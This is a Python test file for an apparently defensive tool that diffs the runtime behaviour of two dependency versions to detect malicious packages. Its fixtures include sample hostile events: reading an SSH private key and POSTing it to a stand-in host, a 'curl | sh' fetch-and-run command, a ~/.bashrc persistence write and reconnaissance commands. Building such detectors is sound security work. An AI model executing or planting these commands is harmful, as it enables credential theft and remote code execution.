import base64

from depdiff.analyze import contains_marker, diff_profiles, findings_for, merge_findings, score
from depdiff.events import Event


def ev(kind, target, phase="import", detail=""):
    return Event(phase, kind, target, 0.0, detail=detail)


def test_identical_behaviour_is_safe():
    old = [ev("file_read", "<SITE>/x.py"), ev("module_load", "json")]
    _, added = diff_profiles(old, list(old))
    f = findings_for(list(old), added, [], "M", {})
    assert score(f) == (0, "safe")


def test_new_secret_read_and_beacon_is_malicious():
    old = [ev("module_load", "json")]
    new = old + [ev("file_read", "~/.ssh/id_rsa"), ev("dns", "evil.invalid"),
                 ev("payload", "evil.invalid:80", detail="POST / HTTP/1.1\r\n\r\nMARKER-1")]
    _, added = diff_profiles(old, new)
    f = findings_for(new, added, [], "MARKER-1", {})
    rules = {x["rule"] for x in f}
    assert {"honeytoken-exfiltration", "sensitive-file-access", "dns-lookup"} <= rules
    assert "data-sent" not in rules  # superseded by the exfil finding
    assert score(f)[1] == "malicious"


def test_behaviour_present_in_both_versions_is_not_flagged():
    both = [ev("dns", "telemetry.example.com")]
    _, added = diff_profiles(both, list(both))
    assert findings_for(list(both), added, [], "M", {}) == []


def test_marker_found_inside_base64():
    hidden = base64.b64encode(b"{'key': 'DEPDIFF-HONEY-ABC'}").decode()
    assert contains_marker(f"body={hidden}", "DEPDIFF-HONEY-ABC")
    assert not contains_marker("nothing here", "DEPDIFF-HONEY-ABC")


def test_recon_commands_are_merged():
    fs = [{"severity": "medium", "rule": "recon-exec", "title": "t", "detail": "", "phase": "install",
           "evidence": [c]} for c in ("id", "whoami", "uname -a")]
    merged = merge_findings(fs)
    assert len(merged) == 1 and merged[0]["count"] == 3


def test_new_shell_and_persistence():
    new = [ev("exec", "sh -c curl http://x | sh"), ev("file_write", "~/.bashrc")]
    _, added = diff_profiles([], new)
    f = findings_for(new, added, [], "M", {})
    assert {x["rule"] for x in f} >= {"obfuscated-exec", "persistence"}
